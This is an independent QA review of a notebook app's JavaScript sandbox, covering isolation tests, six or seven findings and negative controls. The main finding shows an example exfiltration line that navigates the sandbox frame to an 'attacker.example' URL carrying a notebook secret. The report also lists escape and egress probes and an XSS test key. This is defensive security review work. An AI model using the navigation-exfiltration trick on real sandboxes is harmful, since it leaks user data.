# Notebook Studio — Phase 2 P2-B QA/QC report (independent review)

Reviewer: QA/QC (independent of the coder batch), branch `wp/phase1`, December 2, 2026.
Subject of review: coder commits `1eefb88` (P2-B remediation), `bf4753c` (pre-QA fixes) and
`6df165b` (test strengthening) on top of `c971427` / `36865c9` (P2-A approved by the independent
auditor). Binding spec: `docs/remediation/Notebook_Studio_Phase2B_Handoff.md`.
Trust contract: `docs/security/Notebook_Studio_Trust_Model.md`. Plan:
`notebook_studio_remediation_plan.md` §5 Phase 2 / G2 and §12 (**not modified**).

The independent auditor decision (`docs/audit/Notebook_Studio_Phase2B_Auditor_Decision.md`) is **not**
created here, and **G2 is not declared by this report**.

---

## 1. Verdict

**PASS WITH FINDINGS.**

Every finding the batch was chartered to close (N01 — the JavaScript execution realm) is closed **in
the implementation**, not only in the tests: this was re-derived by reading the whole P2-B
implementation in `scripts/notebook-studio.html`, by byte-exact negative controls, and by 8 families
of independent adversarial probes on Chromium and Firefox over `file://` and loopback HTTP. No
host-realm JavaScript execution path remains; the host has no `window.nbVars`; the frame is an
opaque-origin `sandbox="allow-scripts"` runner with a CSP and a private `MessagePort`; boot, realm
death, detachment, malformed/duplicate/stale messages all fail closed.

Six findings are open (QA-P2B-01 … QA-P2B-06). **None is a blocking defect** and none reopens a
P2-A boundary, but **QA-P2B-01 (Medium)** is a reproducible network-egress path that the
implementation record and the trust model do not disclose and that must be disclosed before the
auditor's decision.

**No application or test file was modified by this review.** The only change committed by QA is
this report.

---

## 2. Scope

| Area | Result |
| --- | --- |
| N01 — host-realm JS execution path | **Closed** (source + runtime probes + matrix + negative control) |
| Host `window.nbVars` removed / inspector reads a snapshot only | **Confirmed** (source + runtime) |
| Runner frame construction (`allow-scripts`, body level, offscreen, static srcdoc, CSP) | **Confirmed** (source + runtime on both browsers) |
| Handshake (`hello`/`init`/`ready`, source validation, 10 s fail-closed) | **Confirmed** (source + S3-09 + probes) |
| Result/vars bounds on both sides; malformed result rejects that run | **Confirmed** (source + S3-15) |
| Realm death / detachment fail closed, no silent recreate, no second frame | **Confirmed** (S3-13/S3-14 + probes) |
| `nbVars` persistence / reload reset / never persisted | **Confirmed** (source + S3-06 + probes) |
| Trust UX (badge, tooltip, language change, no auto-run, no modal) | **Confirmed** (source + runtime) |
| Unchanged contracts (storage keys, schema, Studio Bus, `outputModel`, exports, Markdown sanitizer, preview builders, resize handler, Python/SQL, native save/open) | **Confirmed** (diff-scoped: the app diff has exactly 8 hunks, all inside the badge/header/JS-engine/inspector/pre-warm regions) |
| P2-A regression | **None** (82/82 P2-A rows; full matrix 374/374) |
| Self-navigation egress channel (undisclosed) | **Open — QA-P2B-01** |
| Error-log text for floating async errors | **Open — QA-P2B-02** |
| Implementation-record internal count inconsistency | **Open — QA-P2B-03** |
| S3-12 static-guard coverage gap | **Open — QA-P2B-04** |
| Stability evidence reproducibility | **Informational — QA-P2B-05** |
| Unbounded host-side error-log work from sandbox runtime errors | **Informational — QA-P2B-06** |

---

## 3. Per-row verdicts and evidence

All rows were re-run by QA (§8). "Green" = passed on Chromium **and** Firefox, on `file://` **and**
loopback HTTP, and the guarantee was independently re-derived from the source and from QA's own
probes (§9), not merely from the row's own assertions.

| Row | Coverage | Verdict | Independent evidence (beyond the row's own assertions) |
| --- | --- | --- | --- |
| **S3-01** | host realm isolation | **PASS** | QA REACH probe (all 4 browser×origin combos): `parent.document`, `top.document`, `parent.location.href`, `top.location=`, `parent.location=`, `document.cookie` read **and** write, `localStorage` read/write, `sessionStorage` write, `caches`, `history.pushState` → every one raises `SecurityError` (opaque origin). `window.frameElement === null`, `location.origin === "null"`, `top.frames.length === 1`. Host afterwards: `window.__pwned` undefined, `typeof window.nbVars === "undefined"`, `window.name === ""`, `localStorage` key set = `["np_notebook_state"]` only, host URL/cookie jar unchanged. The HTTP host cookie `nb_host_cookie=SECRET` was present in the host jar and **invisible** to the cell. |
| **S3-02** | storage isolation | **PASS** | Source: the only `localStorage`/`sessionStorage`/`document.cookie` accesses left in the app are the app's own (unchanged). Runtime: `localStorage.setItem` → `SecurityError`, `sessionStorage.setItem` → `SecurityError`, `document.cookie` read/write → `SecurityError`, `indexedDB.open` → error, `caches.open` → error. Host sentinel `np_p2b_sentinel` byte-identical; `np_`-prefixed key set unchanged; `nb_pwned`/`np_p2b_session` absent. |
| **S3-03** | DOM isolation | **PASS** | Source: the app never hands the cell a DOM handle. Runtime: the sandbox's `document.querySelectorAll('.notebook-cell').length === 0`, `typeof showToast === "undefined"`, `!document.getElementById('cellsList')`; the host keeps its cells and its `#cellsList`, has no `#sandbox-dom`, and its title is unchanged. QA also confirmed the sandbox's `document.body.appendChild(marker)` cannot reach the host DOM (the host body has no such node). |
| **S3-04** | network egress (CSP) | **PASS** *(with QA-P2B-01)* | QA EGRESS probe, extended well beyond the row: `fetch` (http + `file://`), `XMLHttpRequest`, `WebSocket`, `EventSource`, `sendBeacon`, `Image().src`, `import()` (http **and** `blob:`), `<script src>`, `<link rel=stylesheet>`, `new Worker(http)`, `new Worker(blob:)` (with an inline `fetch` payload), `<iframe src>`, `Audio`, `<iframe srcdoc>` — **every probe produced 0 harness hits on all 4 browser×origin combos**. `sendBeacon` returns `true` ("queued") on Chromium but the dispatch is CSP-blocked (0 hits, the authoritative criterion). `blob:` workers never execute (no `message` was ever received from them). **Exception: self-navigation of the sandbox frame is NOT covered by the CSP — see QA-P2B-01.** |
| **S3-05** | console / `Out:` / error compatibility | **PASS** *(pre-green regression guard)* | QA cross-app comparison against the byte-exact legacy app `36865c9` and `1eefb88`: the rendered lines **and** the CSS classes are byte-identical on all three apps and both browsers (`A 1 {\n  "x": 1\n}`, `⚠️ W`, `ℹ️ I`, `❌ E`, `[\n  {\n    "a": 1\n  }\n]`, `Out: {\n  "ok": true\n}`; classes `output-stdout`×3, `output-stderr`, `output-stdout`, `output-return`). Drop-logs-on-error, `[!]` prompt and the error-log entry are unchanged. The two §1.1 cells were re-verified against the legacy app (see §6). |
| **S3-06** | `nbVars` persistence / isolation / reload | **PASS** | Source: `window.nbVars = window.nbVars || {}` deleted; the only remaining `window.nbVars` tokens are inside `buildJsRunnerSrcdoc`'s bootstrap string. Runtime: `typeof window.nbVars === "undefined"`, `typeof window.count === "undefined"`, `typeof window.fn === "undefined"` on the host; the sandbox's `window.nbVars === nbVars`; the object survives across cells and across a notebook switch; after a reload `nbVars.count` is `undefined` and a fresh run yields `1` again (QA re-measured: `Out: A`, `n` = 1 after reload). Functions/objects persist by reference inside the sandbox (`nbVars.fn()` returned `42` in the same session). |
| **S3-07** | inspector | **PASS** | Source: `updateVariableInspector` now reads `jsVarSnapshot` (parent-side) only, via `await requestJsVarsSnapshot()`; the Python introspection block is byte-identical. Runtime: rows carry `lang="js"`, the correct `type` and `preview`; the hostile key `<img src=x onerror=window.__ix=1>` is rendered as **text** (0 `<img>` elements, `window.__ix` undefined); the on-demand refresh surfaces the asynchronously added `late` variable; rows persist across close/reopen. QA additionally confirmed the inspector contains **no** forged row after the forged-message probe and **no** `nbVars` value other than through the snapshot. |
| **S3-08** | protocol/source validation, forged messages | **PASS** | Source: the only `hello` handler validates `e.source === jsRunnerFrame.contentWindow` and removes itself after the first valid hello. Runtime (QA extension): forged `hello` / `init` / `ready` / `result` / `vars` / `runtime-error` window messages posted **from the host page itself** (not only from an HTML preview) produced **0** error-log entries, **0** console errors, no `FORGED` text in any output, no forged inspector row, the runner frame count stayed **1**, and the subsequent real run produced `REAL-RUN` / `Out: OK`. No `window.jsRunnerPort` / `jsRunnerFrame` / `jsVarSnapshot` global exists and `Object.keys(window)` matches `/nbVars|jsRunner|jsVar/` → **empty** (the IIFE stays closed). |
| **S3-09** | fail-closed boot | **PASS** | Source: `ensureJsRunner()` is idempotent, never retried, and the 10 s timer rejects with `JavaScript sandbox failed to start (isolated execution unavailable)`. The row uses an **API-boundary double** (`HTMLIFrameElement.prototype.srcdoc` setter stubbed out), not an app hook. Runtime: the row takes 10.8–14.1 s (the boot timeout is consumed by design), the prompt is `[!]`, the error log gains an entry, `window.__pwned` stays undefined, and there is **no** host fallback. |
| **S3-10** | import / transfer never auto-run | **PASS** | Source: `runCell` is invoked only from Shift-Enter / Ctrl-Enter / Alt-Enter, the run button and `btnRunAll` — there is no auto-run call site anywhere. Runtime: the seeded cell and the Studio-Bus transfer both appear with **no** output and no host marker; an explicit run yields `Out: IMPORTED` and both markers stay undefined. |
| **S3-11** | concurrent attribution | **PASS** *(pre-green regression guard)* | The row is also green on the pre-P2-B app (see §6). QA re-derived the attribution rule from the source: per-run ids (`jsrun-<seq>-<t>`) are registered in `jsPendingRuns` and the **first** response for an id wins; duplicate/stale ids are ignored. |
| **S3-12** | static source guard | **PASS** *(with QA-P2B-04)* | The guard reads `h.APP_PATH`, so it follows the `NB_APP_PATH` override; it fails on the pre-P2-B app (negative control, §6), proving it is not vacuous. QA independently grepped the whole app: exactly **one** `new Function` (inside the bootstrap string), **zero** `eval(`, **zero** `setTimeout(string)`. The guard's coverage gap is QA-P2B-04. |
| **S3-13** | realm death fail-closed (beyond the minimum) | **PASS** | Source: the iframe `load` listener counts loads; the first load is the bootstrap's own, any later load calls `markJsRunnerDead()` (rejects pending runs, closes the port, logs, never recreates). Runtime (QA): the cell's `location.reload()` and `location.href = 'about:blank'` both produce `JavaScript sandbox was terminated; reload the page`, prompt `[!]`, no `Out:` line, no host marker, the dead state is **sticky**, and the frame count stays **1** (no second frame, no silent recreate). |
| **S3-14** | detachment fail-closed (beyond the minimum) | **PASS** | Source: `runInJsSandbox` rejects with `JavaScript sandbox is unavailable` when the frame is not `isConnected`. Runtime (QA): after a host-side `.remove()` the run reports exactly that message, the prompt is `[!]`, no `Out: RAN`, the frame count stays **0** (no recreation) and the behaviour is identical on a second run. |
| **S3-15** | bounded logs / result / vars (beyond the minimum) | **PASS** | Source: the frame caps at 2000 log entries / 200,000 chars, 100,000 result chars, 500 var rows / 64,000 chars; the host re-validates and re-caps **independently** in `validateJsResult` / `sanitizeJsVarRows` (2000 / 200,000, 100,000, 500 / 64,000, strings 200). Runtime: the 200,001-char log is dropped with the exact note and `Out: 1` still rendered (output < 2000 chars); the 100,001-char result renders exactly 100,000 `y` plus the note (counted exactly); 501 `nbVars` keys render exactly 500 real rows plus the single synthetic `… / truncated / variable snapshot truncated` row, and a refresh re-renders exactly 501 rows without freezing. |

---

## 4. Findings

### QA-P2B-01 — A JavaScript cell can still make an arbitrary outbound request by navigating the sandbox frame (the CSP does not cover it) — **Medium**

**Where:** `scripts/notebook-studio.html` — the runner frame's CSP
(`default-src 'none'; script-src 'unsafe-inline' 'unsafe-eval'`) and the sandbox flags
(`sandbox="allow-scripts"`, no `allow-top-navigation`, no `allow-top-navigation-by-user-activation`).

**What.** The CSP governs *subresource* loads inside the runner document. It does **not** govern the
runner document's own top-level navigation, and the sandbox flags only forbid navigating the **host**
page, not the runner frame itself. A cell can therefore do
`location.href = 'https://attacker.example/?d=' + encodeURIComponent(nbVars.secret)` and the browser
will issue that request.

**Reproduction (QA, all four browser × origin combinations):**

```js
// cell source
location.href = 'http://127.0.0.1:<harness-port>/navtarget';
return 'NAVIGATING';
```

| | chromium/file | chromium/http | firefox/file | firefox/http |
| --- | --- | --- | --- | --- |
| harness hit counter after the run | **1** | **1** | **1** | **1** |
| first run | `[1]`, `Out: NAVIGATING` | same | same | same |
| next run | `[!]` `JavaScript sandbox was terminated; reload the page` | same | same | same |
| runner frame count | 1 (no recreate) | 1 | 1 | 1 |

The same counter stays at **0** for every other mechanism QA tried (fetch, XHR, WebSocket,
EventSource, beacon, image, `import()`, `<script src>`, `<link>`, worker, `blob:` worker, iframe,
audio) — the self-navigation is the **only** egress path QA could find.

**Impact.** Bounded and fail-closed, but real:
* the runner dies immediately afterwards (the load counter fires → `markJsRunnerDead()`), so the
  amplification is **one request per realm** (per page load), not a flood;
* no host secret is reachable (opaque origin — `parent.document`, cookies, storage and app globals
  are all unreachable, see §3), so the exfiltratable payload is limited to what the cell itself holds
  or what the user placed in `nbVars`;
* no P2-A boundary is affected and the host stays intact.

**Why it matters.** The implementation record §8 presents the CSP as the egress proof
("the CSP meta tag IS enforced inside the sandboxed `srcdoc` document"), and the trust model's P2-B
paragraph reads "network egress (fetch/XHR/WebSocket/beacon/image/import()/external scripts/workers)
… are blocked by the sandbox AND the CSP" — an enumeration that *reads* as a blanket statement. The
handoff §7.3 says "Network access from JS cells is blocked by CSP", while the handoff §2 non-goal
already concedes the cell "can only exfiltrate data it created or that the user placed in `nbVars`".
The implementation is consistent with the enumerated mechanisms, but **the undisclosed self-navigation
channel is the one path that makes the §2 non-goal's exfiltration sentence true**, and no artefact
says so.

**Remediation (for the coder / orchestrator; QA did not change the app).**
1. **Disclose** the channel in the trust model §4 residuals, the implementation record §2/§9 and
   (via the orchestrator) the handoff §7/§8: "a JS cell can navigate its own sandbox frame, which
   produces at most one outbound request per realm before the runner fails closed; it cannot read
   host data, and the request carries only cell-owned data."
2. Optionally make the failure mode explicit instead of generic: the frame could post a distinct
   `runtime-error` (e.g. "sandbox navigation attempted") from a `pagehide`/`beforeunload` hook, so
   the user sees "navigation blocked" rather than the generic "terminated; reload the page".
3. A CSP-only mitigation is **not** available: `navigate-to` is not implemented in Chromium or
   Firefox, and no sandbox flag forbids self-navigation. The existing load-counter fail-closed
   behaviour is the correct mitigation and is already in place.

### QA-P2B-02 — The error-log text for floating async errors changed (undocumented) — **Low**

**Where:** `scripts/notebook-studio.html` — the frame's `unhandledrejection` / `error` handlers
(`postRuntimeError`) versus the host's legacy `window.addEventListener('unhandledrejection'/'error')`.

**Evidence (QA, byte-exact legacy app vs current app, both browsers):**

| event | pre-P2-B `36865c9` | current `6df165b` |
| --- | --- | --- |
| floating `Promise.reject` (Chromium) | `System` / **"Unhandled Promise: floating-rejection"** | `System` / **"floating-rejection"** |
| floating `Promise.reject` (Firefox) | `System` / "Unhandled Promise: floating-rejection" | `System` / "floating-rejection" |
| async `throw` (Firefox) | `System` / "Error: async-throw" **+ snippet `file:///…html line 3201 > Function:4`** | `System` / "Error: async-throw" (no snippet) |

The row count, the `System` source and the visibility of the entry are preserved; only the message
text and (on Firefox) the `filename:lineno` snippet differ. The handoff §7 item 7 claims "error
messages … are unchanged", and neither the implementation record's compatibility list (§2) nor the
trust model mentions this difference.

**Remediation.** Either add the change to the implementation record §2 compatibility list (and to the
handoff §7 list, via the orchestrator), or restore byte-identical log text by prefixing
`"Unhandled Promise: "` in the frame's `unhandledrejection` post and carrying `filename:lineno` in
the frame's `error` post.

### QA-P2B-03 — The implementation record's own counts are internally inconsistent (stale figures) — **Low**

**Evidence.** Implementation record §1.1 and §6.1 state *"stability 230/230"* and *"a fresh full
matrix 362/362"*; §6's table and the cycle log state *"290/290"* and *"374/374"*. The current spec
has **58** tests (×5 = **290**) and the current matrix has **374** tests — the §1.1/§6.1 figures
belong to the pre-S3-13/14/15 spec (46 tests × 5 = 230; 362 = 46 + 316). The cycle log is correct.

**Impact.** Documentation only; every underlying claim is independently re-derivable and my runs
match the §6 / cycle-log figures (see §8).

**Remediation.** Correct §1.1 and §6.1 to 290/290 and 374/374, or state explicitly that those
figures refer to the 46-test spec.

### QA-P2B-04 — S3-12 does not assert that the *only* `new Function` / `eval` in the app lives inside `buildJsRunnerSrcdoc` — **Low**

**Evidence.** The static guard slices `executeJavaScript` … `executeHtml` and asserts that slice has
no `new Function` / `eval(`, and separately asserts that `window.nbVars` occurs **only** inside the
`buildJsRunnerSrcdoc` builder. A `new Function` (or `eval(`) added anywhere else in the host — e.g.
inside `executePython`, or in a new function defined after `executeHtml` — would **not** be caught.

QA verified independently (grep over the whole app): exactly one `new Function`, at line 3352 inside
the bootstrap string; **zero** `eval(`; **zero** `setTimeout(string)` (all five `setTimeout` call
sites take function references). The boundary is therefore sound **today**; the guard is simply
narrower than the handoff §9 S3-12 description implies.

**Remediation (test-only).** Strengthen S3-12 to assert that `src` **minus** the
`buildJsRunnerSrcdoc` builder contains no `new Function` and no `eval(` (and, ideally, assert the
complete CSP meta string `default-src 'none'; script-src 'unsafe-inline' 'unsafe-eval'` rather
than two fragments). The runtime rows S3-01…S3-04 would still catch a host-realm execution
regression, so the boundary is not unguarded in the meantime.

### QA-P2B-05 — The stability evidence is only conditionally reproducible, and the flake is environmental (not a P2-B regression) — **Informational**

**Evidence.**
* QA stability attempt **1**: `npx playwright test tests/phase2b-js-isolation.spec.js --project=chromium --project=firefox --repeat-each=5` → **280 passed / 10 failed**. All 10 failures are **Firefox** rows and all 10 are `TimeoutError: page.waitForSelector: Timeout 60000ms exceeded` at `tests/helpers.js:206` (`waitForApp`) — **zero assertion failures**.
* QA stability attempt **2** (the required second repetition): **290 passed / 0 failed**.
* **Environmental control** on the *unchanged* Phase 1 code: `npx playwright test tests/phase1-persistence.spec.js --project=firefox --repeat-each=5` → **440 passed / 10 failed**, with the **identical** 10 failures at `tests/helpers.js:206`. This proves the flake class is environmental (the documented QA-P2A-03/-04 CDN boot-budget class) and **not** a P2-B regression.
* The failing page snapshot shows the app chrome rendered (toolbar, tab, cell header, the `sandboxed` badge with the correct title, the status bar) but **no CodeMirror editor**, plus "1 Error" in the status bar — i.e. the CodeMirror CDN script did not load/parse under load.
* Measured headroom (QA, 12 samples per browser): boot (`goto` → `.notebook-cell .CodeMirror` visible) **min/median/max = 409 / 459 / 731 ms** (Chromium) and **452 / 525 / 744 ms** (Firefox); run (click → prompt leaves `[*]`) **53–92 ms** (Chromium) and **57–248 ms** (Firefox). The 60 s budgets are 80–150× the measured median, and the observed failures were **>60 s** (a CDN stall), not in the 30–60 s band the widening newly admits.

**Assessment of the test-only widening (`waitForApp` 30→60 s, prompt poll 30→60 s).** It cannot mask
a functional regression in these rows:
* the boot assertion is "the CodeMirror editor is visible" — a longer budget can only convert a
  *slow boot* into a pass; the runner pre-warm adds one synchronous `document.createElement('iframe')`
  + `appendChild` (measured boot unchanged at <1 s), so a P2-B-induced boot regression of 30–60 s is
  not physically plausible;
* the prompt poll's first stage waits for the prompt to reach running-or-finished, the second for it
  to leave `[*]`. The longest *legitimate* wait inside any P2-B row is ≈1.15 s (S3-02/S3-04's own
  probe timeouts); a P2-B execution regression would have to take 30–60 s to appear, and the measured
  run time is ≤250 ms;
* the widening is therefore **not** the root cause of the flake and does not paper over the S3-13 /
  S3-14 / S3-15 fail-closed paths (those are bounded by their own assertions, not by a wait).

**Recommendation.** No code change required. The record's §6 note is honest about the first-attempt
flake; QA's finding is only that the §6 table presents "290/290" without the "green on re-run"
qualifier in the table cell itself. If the orchestrator wants a hard bound, the global
`test.setTimeout(120000)` already provides one, and an explicit CDN-availability assertion would be
strictly better than a longer wait.

### QA-P2B-06 — Sandbox runtime errors can drive unbounded host-side error-log work (pre-existing, not a P2-B regression) — **Informational**

**Evidence.** A cell throwing 3000 *distinct* async errors produced, on all three apps:

| app | error-log rows | badge count | cell wall time |
| --- | --- | --- | --- |
| pre-P2-B `36865c9` | 50 | 48 | 8,026 ms |
| pre-QA-fix `1eefb88` | 50 | 47 | 9,560 ms |
| current `6df165b` | 50 | 48 | 8,655 ms |

The row count is capped (`MAX_LOG_ENTRIES = 50`) and the badge is bounded, so there is no unbounded
*storage*. The **work** is O(messages): every `logError` call rebuilds the whole error-log DOM.
Identical on the pre-P2-B app → **not** a P2-B regression; it is exactly the handoff §2 non-goal
("No CPU/time/memory limit … Phase 3 covers timeouts/cancellation").

**Recommendation.** No P2-B action. Recorded so the auditor does not mistake it for a new P2-B
amplification; it belongs to the Phase-3 availability work.

---

## 5. Source-level review (independent of S3-12)

**5.1 No host-realm execution path.** `grep` over the whole app: `new Function` appears **once**, at
app line 3352, inside the `bootstrap` string literal of `buildJsRunnerSrcdoc` (the sandbox realm);
`eval(` appears **zero** times; `setTimeout` is called **five** times, always with a function
reference (no string form). `executeJavaScript` (line 3639) contains exactly one call to
`runInJsSandbox` (line 3645) and no other evaluation; `runCell` calls `executeJavaScript` exactly
once (line 3061). There is no `Function` fallback, no host-side `eval`, and no host-side
`setTimeout(string)` anywhere. **Confirmed.**

**5.2 The host has no `window.nbVars`.** The only `window.nbVars` tokens in the app are lines 3260,
3287 and 3355 — all inside the `buildJsRunnerSrcdoc` bootstrap string — plus comments at 3215/4018.
`grep` confirms: no host-realm read or write of `window.nbVars` remains. The inspector reads
`jsVarSnapshot` (a parent-side array of plain objects) and can therefore never obtain a live host
object. **Confirmed.**

**5.3 Frame construction (runtime-verified on all four browser×origin combinations).** Exactly one
`iframe[data-nb-js-runner]`: `sandbox="allow-scripts"` (never `allow-same-origin` — `grep` finds
`allow-same-origin` in no attribute value in the whole app), `aria-hidden="true"`, `tabIndex = -1`,
`style="position:fixed;left:-10000px;top:0;width:1px;height:1px;border:0;"`, `parentElement ===
document.body`, `className === ""` (so it is **not** matched by `.html-preview-frame` /
`.css-preview-frame` — the app's only iframe selector is
`document.querySelectorAll('iframe.html-preview-frame')` at line 3984, plus the CSS rules at 640/667/677).
The `srcdoc` is a **static** string: `buildJsRunnerSrcdoc()` interpolates nothing but two constants
(the CSP meta and the bootstrap literal) — no user code, no cell content, no interpolation of any
kind. The CSP meta is verbatim `default-src 'none'; script-src 'unsafe-inline' 'unsafe-eval'`.
**Confirmed.**

**5.4 Handshake.** The frame posts `{channel:'nb-js-runner',type:'hello'}` to `window.parent` with
target `'*'`; the host accepts it **only** when `e.source === jsRunnerFrame.contentWindow`
(line 3458) and then removes the listener (line 3460) — a second (forged) `hello` can never be
accepted. The host creates the `MessageChannel`, keeps `port1` (its `onmessage` is
`handleJsRunnerPortMessage`) and transfers `port2` in the `init` message. The frame validates
`e.source === window.parent`, the channel, the type and `e.ports[0]`, removes its window listener,
adopts `port2`, binds `post = port.postMessage.bind(port)` **before** any user code can exist, and
posts `ready`. The host resolves the boot promise on `ready` and clears the 10 s timer; the timer
rejects with `JavaScript sandbox failed to start (isolated execution unavailable)`. All later traffic
uses the private port. **Confirmed.**

**5.5 No pending-forever / no host-fallback paths.** `post` failures are caught (the pending entry is
deleted and the run is rejected with `JavaScript sandbox is unavailable`); the port is closed only by
`markJsRunnerDead`, which rejects **all** pending runs; a detached frame is detected by
`frame.isConnected`; a navigated frame is detected by the load counter. The only pending-forever path
QA could construct is a **host-side** detach *during* an in-flight run (QA-P2B-07 below) — it is not
reachable from a JS cell. There is no fallback to the host anywhere. **Confirmed.**

**5.6 Bounds on both sides.** The frame caps logs (2000 entries / 200,000 chars), the result text
(100,000 chars) and the var snapshot (500 rows / 64,000 chars / 200 chars per string); the host
re-validates and re-caps **independently** in `validateJsResult` (lines 3552-3591) and
`sanitizeJsVarRows` (3529-3549). A malformed result for a pending id rejects **that run** with
`JavaScript sandbox returned an invalid result` (line 3523) and never throws out of the message
handler. Duplicate/stale ids are ignored (the id is deleted from `jsPendingRuns` on the first
response). **Confirmed.**

**5.7 Realm death / detachment.** `markJsRunnerDead` sets `jsRunnerDead`, closes the port, rejects
pending runs and pending vars requests, clears both maps and logs the message once. `ensureJsRunner`
is idempotent (one promise, one frame, one port) and is **never retried** after a rejection, so
there is no silent recreate and no second frame. QA verified at runtime: frame count stays 1 after
realm death and 0 after detachment, across repeated runs. **Confirmed.**

**5.8 `nbVars` contract.** The object is created once in the bootstrap (`window.nbVars = {}`),
persists across runs and across notebook switches in the session, and resets on reload (a new
realm). It is **never** persisted: no storage key, no export path, and the app's persisted-cell
mapping (`toPersistedCell`) is byte-identical to the pre-P2-B app. QA verified at runtime that a
random `nbVars` secret appears in neither `np_notebook_state` nor the host DOM. Functions and objects
persist **by reference inside the sandbox only** (`nbVars.fn()` returned `42` in a later cell);
the host only ever sees the string snapshot. **Confirmed.**

**5.9 Trust UX.** The badge is emitted by `renderCells` only for `cell.language === 'javascript'`
(inside `.cell-header-left`, after `.cell-prompt`), the run-button title is
`Run Cell in isolated sandbox (Shift+Enter)`, and `langSelect.onchange` adds/removes the badge and
swaps the tooltip **without a rebuild**. QA verified all three transitions live (JS → Python → JS).
The badge title contains no apostrophe. **No confirmation modal was added.** `runCell` is reachable
only from Shift-Enter / Ctrl-Enter / Alt-Enter, the run button and `btnRunAll`; import, restore and
Studio-Bus transfer never call it. **Confirmed.**

**5.10 Unchanged contracts.** The app diff between `36865c9` and `6df165b` has exactly **8 hunks**,
all inside: the `.cell-sandbox-badge` CSS rule (line ~501), the cell header (2775-2788), the
`langSelect.onchange` handler (2882-2896), the JS engine block (3207-3657), the inspector
(4018-4067) and the pre-warm (4845-4849). `createOutputContext`, `renderOutputBlock(s)`,
`outputModel`, `saveState`, `toPersistedCell`, `exportHtml`/`exportJson`/`exportIpynb`/
`exportMarkdown`, the Markdown sanitizer, the CSS/HTML preview builders, the error log, the resize
handler, the Studio Bus (`gemini_studio_bus`, `gemini_studio_transfer_queue_v1`), the storage keys
(`np_notebook_state`, `np_notebook_state_recovery`) and `schemaVersion = 1`, the Python/SQL engines
and the native save/open flows are **byte-identical** to the pre-P2-B app. The runner frame carries
no class and is therefore invisible to `.html-preview-frame` / `.css-preview-frame` and to the resize
handler. QA verified at runtime that the frame survives Clear-Outputs, adding a JS cell, adding a
Python cell, deleting a cell (a full `renderCells` rebuild) and a tab switch — exactly **1** frame
throughout, still a child of `document.body`, and a run after the rebuild works. **Confirmed.**

**5.11 The `console.table` change in `bf4753c` — confirmed behaviourally a no-op.** The record's §7.1
self-correction is **correct**. `safeString(v)` is `try { return _String(v); } catch (e) { return ""; }`,
so its `try` block wraps only `_String(v)`; the argument `_JSON_stringify(arg, null, 2)` is evaluated
**before** `safeString` is entered, so a stringify `TypeError` propagates in both variants, and
`JSON.stringify` never returns a non-string, non-`undefined` value, so `safeString(undefined)` and
`String(undefined)` both yield `"undefined"`. QA confirmed this empirically on the byte-exact
`1eefb88` app and on `36865c9`:

| app | `console.table(circular)` | `return {toJSON: () => undefined}` |
| --- | --- | --- |
| pre-P2-B `36865c9` | `[!]` "Converting circular structure to JSON …" (Chromium) / "cyclic object value" (Firefox) | `[1]` `Out: undefined` |
| pre-QA-fix `1eefb88` | `[!]` **identical** | `[*]` **hung** (defect 1 reproduced) |
| current `6df165b` | `[!]` **identical** | `[1]` `Out: undefined` |

→ The `bf4753c` `_String(_JSON_stringify(arg, null, 2))` change is **spec-literal but semantically
equivalent**; S3-05's cell 7 is a **regression lock**, not a discriminator against `1eefb88` — exactly
as the record states. The only discriminating guard for the pre-QA fixes is cell 6. **Confirmed.**

### QA-P2B-07 — A host-side detach of the runner *during* an in-flight run leaves the run pending forever — **Low**

**Where:** `scripts/notebook-studio.html` — `runInJsSandbox` (3594) has no per-run watchdog.

**What.** `runInJsSandbox` rejects when the frame is *already* detached
(`!frame.isConnected` → `JavaScript sandbox is unavailable`). If the frame is removed **while a run
is in flight**, the runner document is destroyed, the `MessagePort` dies, the `result` never arrives,
the `load` counter does not fire (a removal is not a navigation) and the pending promise is never
settled — the cell prompt stays `[*]` indefinitely.

**Reproduction (QA, both browsers):**

```js
// cell 1: await new Promise(function(r){ setTimeout(r, 8000); }); return 'LATE';
await page.locator('.notebook-cell').nth(0).locator('.cell-run-btn').click();
await page.waitForTimeout(700);                                   // the run is in flight
await page.evaluate(() => document.querySelector('iframe[data-nb-js-runner]').remove());
await page.waitForTimeout(12000);                                  // > the cell's own 8 s
// → prompt is still "[*]", output is empty, frame count 0
```

**Impact / reachability.** **Not reachable from a JavaScript cell**: the sandbox cannot reach the host
DOM (opaque origin, `window.frameElement === null`, `parent.document` throws `SecurityError`), so the
only actor that can detach the runner is the host page itself (an app bug, an extension, or a
developer). The affected cell is left in the running state — a cosmetic/UX defect with no security
consequence and no host fallback. **Severity: Low.**

**Remediation (optional, Phase-3 friendly).** Settle pending runs when the frame is detached (e.g. a
`MutationObserver` on the runner's parent, or a periodic `frame.isConnected` check inside
`runInJsSandbox`), or add a per-run watchdog when Phase 3 introduces execution timeouts.

---

## 6. Negative controls (independent re-derivation)

### 6.1 Pre-P2-B app `36865c9` (byte-exact) — the required control

```powershell
cmd /c "git show 36865c9:scripts/notebook-studio.html > %TEMP%\nb-p2b-prefix-qa.html"
git hash-object %TEMP%\nb-p2b-prefix-qa.html   # 70c1af89a2164a1ae6ea693cbfdf07a02c301481
git rev-parse 36865c9:scripts/notebook-studio.html  # 70c1af89a2164a1ae6ea693cbfdf07a02c301481  (EQUAL)
(Get-Item …).Length                            # 165562
$env:NB_APP_PATH = "$env:TEMP\nb-p2b-prefix-qa.html"
npx playwright test tests/phase2b-js-isolation.spec.js --project=chromium --project=firefox --reporter=list
```

**Result: 50 failed / 8 passed (58 run).** The `NB_APP_PATH override ACTIVE — every spec in this run
targets: …` banner was visible.

| Row | chromium @file | chromium @http | firefox @file | firefox @http | Classification |
| --- | --- | --- | --- | --- | --- |
| S3-01 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-02 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-03 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-04 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-05 | **pass** | **pass** | **pass** | **pass** | **pre-green regression guard** |
| S3-06 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-07 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-08 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-09 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-10 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure |
| S3-11 | **pass** | **pass** | **pass** | **pass** | **pre-green regression guard** |
| S3-12 | FAIL (1/browser) | — | FAIL (1/browser) | — | targeted pre-fix failure (static guard) |
